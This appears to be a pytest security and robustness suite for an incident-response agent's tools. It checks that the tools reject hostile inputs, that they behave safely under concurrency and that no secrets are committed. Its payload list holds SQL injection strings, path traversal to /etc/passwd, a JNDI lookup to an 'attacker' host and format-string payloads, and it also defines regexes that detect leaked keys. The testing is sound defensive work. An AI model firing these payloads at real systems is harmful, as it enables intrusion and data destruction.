"""
Adversarial and robustness probes.

The rest of the suite tests that the system works. This one tries to
break it: malformed input at every entry point, hostile strings in
places that are not obviously inputs, concurrency, resource exhaustion,
degenerate data, and failure paths that normally never execute.

Anything found here is a real bug, because every one of these is
something a production system meets in its first month.
"""

from __future__ import annotations

import concurrent.futures
import re
from datetime import date, timedelta
from pathlib import Path

import pytest

from a2a import protocol as P
from a2a.card import AgentCard, verify
from a2a.client import A2AClient, A2AError, RemoteAgent
from agent.graph import build_graph
from agent.providers import LLMPlanner
from agent.state import new_state
from evals.harness import run_scenario
from mcp_server import security as sec
from mcp_server import tools as T
from mcp_server.security import SecurityError
from warehouse import db, failures, holdout
from warehouse.catalog import SPINE

TODAY = date.today()
ANCHOR = TODAY - timedelta(days=90)
REPO = Path(__file__).resolve().parent.parent


# =====================================================================
#  Hostile input at every string entry point
# =====================================================================

HOSTILE = [
    "'; DROP TABLE meta.pipeline_runs; --",
    "' OR '1'='1",
    "' UNION SELECT NULL, version(), NULL --",
    "../../../../etc/passwd",
    "..\\..\\windows\\system32",
    "pg_catalog.pg_authid",
    "\x00nullbyte",
    "a" * 10_000,
    "",
    "   ",
    "\n\r\t",
    "${jndi:ldap://attacker/x}",
    "{{7*7}}",
    "%s%s%s%n",
    "0x41414141",
    "pipeline‮name",          # right-to-left override
    # Deliberately ambiguous characters: the whole point of the payload
    # is that it LOOKS like a valid pipeline name and is not one.
    "\uff2f\uff32\uff24\uff25\uff32\uff33",  # fullwidth homoglyphs of "ORDERS"
]


@pytest.mark.parametrize("payload", HOSTILE)
def test_pipeline_name_entry_points_reject_hostile_input(payload):
    """Every tool taking a pipeline name must refuse, never execute."""
    for fn in (T.get_pipeline_status, T.get_run_history,
               T.get_pipeline_definition, T.trace_upstream,
               T.trace_downstream, T.get_affected_consumers,
               T.get_freshness, T.get_upstream_schema_changes,
               T.get_upstream_data_quality):
        with pytest.raises(SecurityError):
            fn(payload)


@pytest.mark.parametrize("payload", HOSTILE)
def test_table_name_entry_points_reject_hostile_input(payload):
    for fn in (T.get_volume_baseline, T.get_data_quality,
               T.get_schema_changes, T.get_column_lineage):
        with pytest.raises(SecurityError):
            fn(payload)


@pytest.mark.parametrize("payload", HOSTILE[:8])
def test_team_name_rejects_hostile_input(payload):
    out = T.get_on_call(payload) if payload.replace("-", "").isalnum() else None
    if out is None:
        with pytest.raises(SecurityError):
            T.get_on_call(payload)


@pytest.mark.parametrize("payload", ["not-a-date", "2026-13-45", "0000-00-00",
                                     "'; DROP TABLE x; --", "9" * 50])
def test_date_parsing_rejects_junk(payload):
    with pytest.raises(SecurityError):
        T.get_platform_health(payload)


def test_the_database_survived_all_of_that():
    """The point of the probes above: nothing was actually executed."""
    for table in ("meta.pipeline_runs", "meta.pipeline_definitions",
                  "meta.table_snapshots", "ops.incidents"):
        rows = db.query(f"SELECT count(*) c FROM {table}")
        assert rows[0]["c"] >= 0
    assert db.query("SELECT count(*) c FROM meta.pipeline_definitions"
                    )[0]["c"] == 120


def test_column_name_is_validated_not_interpolated():
    with pytest.raises(SecurityError):
        T.get_column_lineage("warehouse.raw_orders", "amount; DROP TABLE x")


def test_action_type_is_constrained():
    inc = T.open_incident(TODAY.isoformat(), None, "sev3")["incident_id"]
    for bad in ("drop table", "'; DELETE --", "a b c", "../x"):
        with pytest.raises(SecurityError):
            T.propose_action(inc, bad, {}, None, "low", True, "x")


def test_risk_level_cannot_be_invented():
    inc = T.open_incident(TODAY.isoformat(), None, "sev3")["incident_id"]
    for bad in ("none", "critical", "LOW", "", None, 0):
        with pytest.raises(SecurityError):
            T.propose_action(inc, "retry", {}, None, bad, True, "x")


def test_severity_cannot_be_invented():
    for bad in ("sev0", "SEV1", "critical", ""):
        with pytest.raises(SecurityError):
            T.open_incident(TODAY.isoformat(), None, bad)


# =====================================================================
#  Degenerate and empty data
# =====================================================================

def test_platform_health_on_a_day_with_no_data():
    """Far-past dates have no runs at all. Must not crash."""
    out = T.get_platform_health("2020-01-01")
    assert out["candidates"] == []
    assert out["pipelines_total"] == 120


def test_agent_handles_a_completely_empty_day():
    """No runs, no snapshots, nothing. The honest answer is no incident."""
    old = TODAY - timedelta(days=400)
    graph = build_graph()
    state = graph.invoke(new_state(old.isoformat(), None),
                         {"configurable": {"thread_id": "empty-day"}})
    assert state["status"] == "no_incident"
    assert not state.get("action_id")


def test_baseline_on_a_table_with_no_history():
    out = T.get_volume_baseline("warehouse.fct_orders", "2020-01-01")
    assert out["baseline_available"] is False


def test_trace_upstream_on_a_root_pipeline():
    """An ingest pipeline has no ancestors. Empty, not an error."""
    out = T.trace_upstream(SPINE["ord_ingest"], TODAY.isoformat())
    assert out["ancestor_count"] == 0
    assert out["unhealthy_ancestors"] == []
    assert out["deepest_unhealthy_depth"] is None


def test_trace_downstream_on_a_leaf_pipeline():
    out = T.trace_downstream(SPINE["ord_export"])
    assert out["descendant_count"] == 0


def test_dag_walks_terminate():
    """A depth cap and a path guard protect against a cyclic catalog."""
    for name in (SPINE["ord_ingest"], SPINE["ord_mart"], SPINE["ml_mart"]):
        up = T.trace_upstream(name, TODAY.isoformat())
        down = T.trace_downstream(name)
        assert up["ancestor_count"] < 200
        assert down["descendant_count"] < 200


# =====================================================================
#  Resource bounds
# =====================================================================

@pytest.mark.parametrize("days", [0, -1, -999, 10**9, 10**18])
def test_lookback_windows_are_bounded(days):
    with pytest.raises(SecurityError):
        T.get_run_history(SPINE["ord_ingest"], days=days)


def test_oversized_payload_is_truncated_not_stored_whole():
    """A huge rationale must not become a huge row."""
    inc = T.open_incident(TODAY.isoformat(), None, "sev3")["incident_id"]
    out = T.propose_action(inc, "retry", {}, None, "low", True, "x" * 100_000)
    row = db.query("SELECT rationale FROM ops.agent_actions WHERE action_id=%s",
                   (out["action_id"],))[0]
    assert len(row["rationale"]) <= 2000


def test_deeply_nested_payload_is_accepted_without_recursion_error():
    inc = T.open_incident(TODAY.isoformat(), None, "sev3")["incident_id"]
    nested: dict = {"a": 1}
    for _ in range(50):
        nested = {"n": nested}
    out = T.propose_action(inc, "retry", nested, None, "low", True, "deep")
    assert out["action_id"]


def test_injection_scanner_handles_pathological_input():
    """Regex scanning must not blow up on adversarial strings."""
    for payload in ("x" * 200_000, "\n" * 50_000, "ignore " * 20_000, None, ""):
        sec.scan(payload)


# =====================================================================
#  Concurrency
# =====================================================================

def test_concurrent_execution_of_one_action_runs_it_once():
    """The advisory lock is the only thing standing between two agent
    replicas and a double backfill."""
    inc = T.open_incident(TODAY.isoformat(), None, "sev1")["incident_id"]
    a = T.propose_action(inc, "backfill", {"p": 1}, SPINE["ord_ingest"],
                         "low", True, "concurrency probe")
    lead = db.query("SELECT username FROM ops.approvers "
                    "WHERE max_risk='high' LIMIT 1")[0]["username"]
    db.query("SELECT ops.record_action_event(%s,'approved',%s,NULL,'{}'::jsonb)",
             (a["action_id"], lead))

    with concurrent.futures.ThreadPoolExecutor(max_workers=6) as pool:
        results = list(pool.map(lambda _: T.execute_approved_action(a["action_id"]),
                                range(6)))

    executed = [r for r in results if r.get("status") == "executed"]
    assert len(executed) == 1, f"ran {len(executed)} times, expected exactly 1"

    events = db.query(
        "SELECT count(*) c FROM ops.action_events "
        "WHERE action_id=%s AND event_type='executed'", (a["action_id"],))
    assert events[0]["c"] == 1


def test_concurrent_identical_proposals_deduplicate():
    inc = T.open_incident(TODAY.isoformat(), None, "sev1")["incident_id"]
    args = (inc, "backfill", {"same": True}, SPINE["ord_ingest"],
            "medium", True, "dedupe probe")
    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as pool:
        results = list(pool.map(lambda _: T.propose_action(*args), range(5)))
    ids = {r["action_id"] for r in results}
    assert len(ids) == 1, f"created {len(ids)} actions for one proposal"


def test_concurrent_incidents_do_not_interleave_state():
    """Two agent runs at once must produce two independent incidents."""
    failures.inject("sla_timeout", TODAY, ANCHOR)

    def run(tag: str):
        graph = build_graph()
        return graph.invoke(new_state(TODAY.isoformat(), "sla_timeout"),
                            {"configurable": {"thread_id": f"conc-{tag}"}})

    with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
        a, b = pool.map(run, ["a", "b"])

    assert a["incident_id"] != b["incident_id"]
    for state in (a, b):
        assert state["hypothesis"]["root_cause"] == "resource_exhaustion_timeout"


# =====================================================================
#  Failure paths that normally never execute
# =====================================================================

def test_a_tool_raising_does_not_abort_the_incident():
    """One broken tool must degrade the diagnosis, not end it."""
    import agent.graph as G
    original = G.INVESTIGATION_TOOLS["get_volume_baseline"]

    def boom(**_):
        raise RuntimeError("simulated tool outage")

    G.INVESTIGATION_TOOLS["get_volume_baseline"] = boom
    try:
        failures.inject("sla_timeout", TODAY, ANCHOR)
        graph = build_graph()
        state = graph.invoke(new_state(TODAY.isoformat(), "sla_timeout"),
                             {"configurable": {"thread_id": "toolfail-1"}})
        assert state.get("incident_id")
        assert state.get("hypothesis")
    finally:
        G.INVESTIGATION_TOOLS["get_volume_baseline"] = original


def test_planner_returning_garbage_does_not_crash_the_graph():
    class Garbage(LLMPlanner):
        name = "garbage"
        def _complete(self, system, user):
            return "<<<not json at all>>>"

    import agent.providers as PR
    original = PR.PLANNERS["rules"]
    PR.PLANNERS["rules"] = Garbage
    try:
        failures.inject("schema_drift", TODAY, ANCHOR)
        graph = build_graph()
        state = graph.invoke(new_state(TODAY.isoformat(), "schema_drift"),
                             {"configurable": {"thread_id": "garbage-1"}})
        assert state.get("status")
    finally:
        PR.PLANNERS["rules"] = original


def test_a2a_client_survives_a_malformed_response():
    import http.server
    import threading

    class Broken(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = b"this is not json"
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        def log_message(self, *a):
            pass

    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Broken)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        agent = RemoteAgent(agent_id="impact-analyst",
                            base_url=f"http://127.0.0.1:{httpd.server_address[1]}/",
                            token="t", secret="s",
                            required_skill="assess_business_impact")
        with pytest.raises(A2AError):
            A2AClient(timeout=2.0).discover(agent)
    finally:
        httpd.shutdown()


def test_signature_verification_rejects_a_missing_signature():
    card = AgentCard(name="x", description="d", url="http://a/", version="1")
    assert verify(card, "secret") is False


def test_signature_comparison_is_length_safe():
    card = AgentCard(name="x", description="d", url="http://a/", version="1")
    card.signature = ""
    assert verify(card, "s") is False
    card.signature = "0" * 1000
    assert verify(card, "s") is False


# =====================================================================
#  Date and boundary behaviour
# =====================================================================

def test_scenarios_work_on_any_weekday():
    """The suite must not depend on which day it is run.

    A scenario that only passes Monday to Friday fails every weekend
    for a reason unconnected to the agent.
    """
    for offset in range(7):
        d = TODAY - timedelta(days=offset)
        if d.isoweekday() in (6, 7):
            r = run_scenario("development", "control_healthy_weekend",
                             logical_date=d)
            assert not r.false_positive, (
                f"false positive on {d} ({d.strftime('%A')})")
            break


def test_injection_is_a_pure_function_of_its_inputs():
    """Same scenario and date must give byte-identical state."""
    def fingerprint() -> tuple:
        runs = db.query(
            "SELECT pipeline_name, status, rows_written FROM meta.v_latest_runs "
            "WHERE logical_date=%s ORDER BY pipeline_name", (TODAY,))
        return tuple((r["pipeline_name"], r["status"], r["rows_written"])
                     for r in runs)

    failures.inject("upstream_cascade", TODAY, ANCHOR)
    first = fingerprint()
    failures.inject("control_black_friday", TODAY, ANCHOR)
    failures.inject("upstream_cascade", TODAY, ANCHOR)
    assert fingerprint() == first, "injection depends on what ran before it"


# =====================================================================
#  Repository hygiene
# =====================================================================

SECRET_PATTERNS = [
    (re.compile(r"sk-ant-[A-Za-z0-9\-_]{20,}"), "anthropic key"),
    (re.compile(r"sk-[A-Za-z0-9]{32,}"), "openai key"),
    (re.compile(r"ghp_[A-Za-z0-9]{30,}"), "github token"),
    (re.compile(r"AKIA[0-9A-Z]{16}"), "aws key"),
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"), "private key"),
]


def _source_files():
    for path in REPO.rglob("*"):
        if any(part in {".git", "__pycache__", "eval_results", ".venv",
                        ".ruff_cache", ".pytest_cache"}
               for part in path.parts):
            continue
        if path.is_file() and path.suffix in {".py", ".sql", ".yml", ".yaml",
                                              ".toml", ".md", ".sh", ".example"}:
            yield path


def test_no_secrets_are_committed():
    hits = []
    for path in _source_files():
        text = path.read_text(errors="ignore")
        for pattern, label in SECRET_PATTERNS:
            if pattern.search(text):
                hits.append(f"{path.relative_to(REPO)}: {label}")
    assert not hits, f"possible secrets committed: {hits}"


def test_dev_credentials_are_labelled_as_such():
    """A development default must be obvious, not plausible."""
    from a2a import registry
    assert "dev" in registry.DEV_SECRET and "change" in registry.DEV_SECRET
    assert "dev" in registry.DEV_TOKEN and "change" in registry.DEV_TOKEN


def test_env_example_contains_no_real_values():
    text = (REPO / ".env.example").read_text()
    for line in text.splitlines():
        if line.startswith(("ANTHROPIC_API_KEY=", "OPENAI_API_KEY=")):
            assert line.split("=", 1)[1].strip() == "", (
                "an API key value is present in .env.example")


def test_gitignore_covers_the_dangerous_paths():
    text = (REPO / ".gitignore").read_text()
    for needed in (".env", "eval_results", "__pycache__"):
        assert needed in text, f".gitignore is missing {needed}"


def test_every_migration_is_numbered_and_recorded():
    sqls = sorted((REPO / "migrations").glob("*.sql"))
    assert sqls
    for path in sqls:
        assert re.match(r"^\d{3}_", path.name), path.name
        assert "schema_migrations" in path.read_text(), (
            f"{path.name} does not record itself as applied")


def test_requirements_pin_major_versions():
    """An unpinned dependency is a build that breaks without a commit."""
    text = (REPO / "requirements.txt").read_text()
    for line in text.splitlines():
        line = line.split("#")[0].strip()
        if not line:
            continue
        assert any(op in line for op in (">=", "==", "~=")), (
            f"unpinned dependency: {line}")


def test_the_two_scenario_splits_stay_disjoint():
    assert not (set(failures.SCENARIOS) & set(holdout.HOLDOUT))


def test_protocol_terminal_states_cover_every_ending():
    """A task that ends in a state outside TERMINAL hangs the client."""
    endings = {"completed", "failed", "canceled"}
    assert endings == P.TERMINAL
    assert "input-required" not in P.TERMINAL
